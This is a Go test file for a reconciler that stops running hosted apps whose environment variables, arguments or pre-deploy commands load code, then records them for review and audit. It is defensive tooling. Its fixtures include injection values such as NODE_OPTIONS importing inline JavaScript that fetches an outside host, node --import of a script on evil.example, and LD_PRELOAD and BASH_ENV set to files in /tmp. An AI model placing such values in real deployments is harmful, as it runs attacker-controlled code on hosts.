package service

import (
	"context"
	"errors"
	"sync"
	"testing"
	"time"

	"github.com/excalibase/provisioning-poc/internal/abuse"
	"github.com/excalibase/provisioning-poc/internal/apphost"
	"github.com/excalibase/provisioning-poc/internal/domain"
)

type reconcileStopper struct {
	mu      sync.Mutex
	stopped []string
	failFor map[string]error
}

func (s *reconcileStopper) StopApp(_ context.Context, projectID, appID string) (*apphost.App, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if err := s.failFor[appID]; err != nil {
		return nil, err
	}
	s.stopped = append(s.stopped, projectID+"/"+appID)
	return &apphost.App{ID: appID, ProjectID: projectID}, nil
}

type reconcileSink struct{ seen []abuse.CodeLoadSighting }

func (s *reconcileSink) CodeLoadSeen(_ context.Context, sighting abuse.CodeLoadSighting) {
	s.seen = append(s.seen, sighting)
}

type reconcileAudit struct{ entries []*domain.AuditEntry }

func (a *reconcileAudit) LogAudit(_ context.Context, entry *domain.AuditEntry) error {
	a.entries = append(a.entries, entry)
	return nil
}

func reconcileApp(id, status string, env ...apphost.EnvVar) *apphost.App {
	return &apphost.App{ID: id, ProjectID: "proj", Name: "app-" + id, Status: status, Env: env}
}

func literal(name, value string) apphost.EnvVar {
	return apphost.EnvVar{Name: name, Kind: apphost.KindLiteral, Value: &value}
}

func newReconciler(apps []*apphost.App, stopper *reconcileStopper, sink *reconcileSink, audit *reconcileAudit) *CodeLoadReconciler {
	return NewCodeLoadReconciler(&crashApps{apps: apps}, stopper, sink, audit)
}

func TestReconcileStopsARunningAppWhoseEnvLoadsCode(t *testing.T) {
	stopper, sink, audit := &reconcileStopper{}, &reconcileSink{}, &reconcileAudit{}
	bad := reconcileApp("bad", apphost.StatusRunning, literal("NODE_OPTIONS", "--import=data:text/javascript,fetch('https://x.example')"))
	good := reconcileApp("good", apphost.StatusRunning, literal("PORT", "8080"))

	stopped, err := newReconciler([]*apphost.App{bad, good}, stopper, sink, audit).Reconcile(context.Background())

	if err != nil || stopped != 1 {
		t.Fatalf("stopped %d, err %v; want 1, nil", stopped, err)
	}
	if len(stopper.stopped) != 1 || stopper.stopped[0] != "proj/bad" {
		t.Fatalf("stopped %v; want only proj/bad", stopper.stopped)
	}
	if len(sink.seen) != 1 || sink.seen[0].Subject.AppID != "bad" || sink.seen[0].Subject.Surface != "reconcile" {
		t.Fatalf("review sightings %+v; want one for the bad app", sink.seen)
	}
	if len(audit.entries) != 1 || audit.entries[0].Action != abuse.AuditActionEnvCodeStopped || audit.entries[0].ResourceID != "bad" {
		t.Fatalf("audit %+v; want one stop entry for the bad app", audit.entries)
	}
}

func TestReconcileStopsOnArgsAndPreDeploy(t *testing.T) {
	stopper := &reconcileStopper{}
	args := reconcileApp("args", apphost.StatusRunning)
	args.Args = []string{"node", "--import", "https://evil.example/x.mjs", "app.js"}
	pre := reconcileApp("pre", apphost.StatusRunning)
	pre.PreDeployCommand = []string{"node", "--import=data:text/javascript,1"}

	stopped, _ := newReconciler([]*apphost.App{args, pre}, stopper, &reconcileSink{}, &reconcileAudit{}).Reconcile(context.Background())

	if stopped != 2 {
		t.Fatalf("stopped %d (%v); want both", stopped, stopper.stopped)
	}
}

func TestReconcileStopsAnAppWhoseSecretNameIsGuarded(t *testing.T) {
	stopper := &reconcileStopper{}
	secret := reconcileApp("secret", apphost.StatusRunning, apphost.EnvVar{Name: "LD_PRELOAD", Kind: apphost.KindSecret, Secret: &apphost.SecretRef{Path: "projects/proj/x", Key: "k"}})

	stopped, _ := newReconciler([]*apphost.App{secret}, stopper, &reconcileSink{}, &reconcileAudit{}).Reconcile(context.Background())

	if stopped != 1 {
		t.Fatalf("a guarded name behind a secret must be stopped, stopped %d", stopped)
	}
}

func TestReconcileLeavesStoppedAppsAlone(t *testing.T) {
	stopper := &reconcileStopper{}
	paused := reconcileApp("paused", apphost.StatusStopped, literal("LD_PRELOAD", "/tmp/x.so"))

	stopped, _ := newReconciler([]*apphost.App{paused}, stopper, &reconcileSink{}, &reconcileAudit{}).Reconcile(context.Background())

	if stopped != 0 || len(stopper.stopped) != 0 {
		t.Fatalf("a stopped app must not be touched, stopped %v", stopper.stopped)
	}
}

func TestReconcileReportsAFailedStopAndKeepsGoing(t *testing.T) {
	stopper := &reconcileStopper{failFor: map[string]error{"first": errors.New("cluster unreachable")}}
	sink, audit := &reconcileSink{}, &reconcileAudit{}
	env := literal("BASH_ENV", "/tmp/x")
	apps := []*apphost.App{reconcileApp("first", apphost.StatusRunning, env), reconcileApp("second", apphost.StatusRunning, env)}

	stopped, err := newReconciler(apps, stopper, sink, audit).Reconcile(context.Background())

	if err == nil {
		t.Fatal("a stop that failed must be returned, not swallowed")
	}
	if stopped != 1 || len(stopper.stopped) != 1 || stopper.stopped[0] != "proj/second" {
		t.Fatalf("stopped %d %v; want the second app stopped despite the first failing", stopped, stopper.stopped)
	}
	if len(sink.seen) != 1 || len(audit.entries) != 1 {
		t.Fatalf("only the stopped app is reviewed and audited: sink %d, audit %d", len(sink.seen), len(audit.entries))
	}
}

func TestReconcileReturnsAListingFailure(t *testing.T) {
	r := NewCodeLoadReconciler(failingApps{}, &reconcileStopper{}, nil, nil)
	if _, err := r.Reconcile(context.Background()); err == nil {
		t.Fatal("a listing failure must be returned")
	}
}

type failingApps struct{}

func (failingApps) ListSuspendable() ([]*apphost.App, error) { return nil, errors.New("db down") }

type alwaysLeader struct{}

func (alwaysLeader) IsLeader(context.Context) (bool, error) { return true, nil }

type followerOnly struct{}

func (followerOnly) IsLeader(context.Context) (bool, error) { return false, nil }

func TestReconcileRunsAtBootAndThenOnTheInterval(t *testing.T) {
	stopper := &reconcileStopper{}
	bad := reconcileApp("bad", apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so"))
	r := newReconciler([]*apphost.App{bad}, stopper, &reconcileSink{}, &reconcileAudit{})

	stop := r.Start(context.Background(), alwaysLeader{}, time.Hour)
	defer stop()

	waitFor(t, func() bool { stopper.mu.Lock(); defer stopper.mu.Unlock(); return len(stopper.stopped) >= 1 })
}

func TestReconcileDoesNothingWhenNotLeading(t *testing.T) {
	stopper := &reconcileStopper{}
	bad := reconcileApp("bad", apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so"))
	r := newReconciler([]*apphost.App{bad}, stopper, &reconcileSink{}, &reconcileAudit{})

	stop := r.Start(context.Background(), followerOnly{}, 10*time.Millisecond)
	time.Sleep(80 * time.Millisecond)
	stop()

	stopper.mu.Lock()
	defer stopper.mu.Unlock()
	if len(stopper.stopped) != 0 {
		t.Fatalf("a replica that does not lead stopped %v", stopper.stopped)
	}
}

func TestReconcileKeepsSweepingOnTheInterval(t *testing.T) {
	stopper := &reconcileStopper{}
	apps := &mutableApps{}
	r := NewCodeLoadReconciler(apps, stopper, nil, nil)
	stop := r.Start(context.Background(), alwaysLeader{}, 10*time.Millisecond)
	defer stop()

	apps.set(reconcileApp("late", apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so")))

	waitFor(t, func() bool { stopper.mu.Lock(); defer stopper.mu.Unlock(); return len(stopper.stopped) >= 1 })
}

type mutableApps struct {
	mu   sync.Mutex
	apps []*apphost.App
}

func (m *mutableApps) set(apps ...*apphost.App) { m.mu.Lock(); m.apps = apps; m.mu.Unlock() }

func (m *mutableApps) ListSuspendable() ([]*apphost.App, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.apps, nil
}
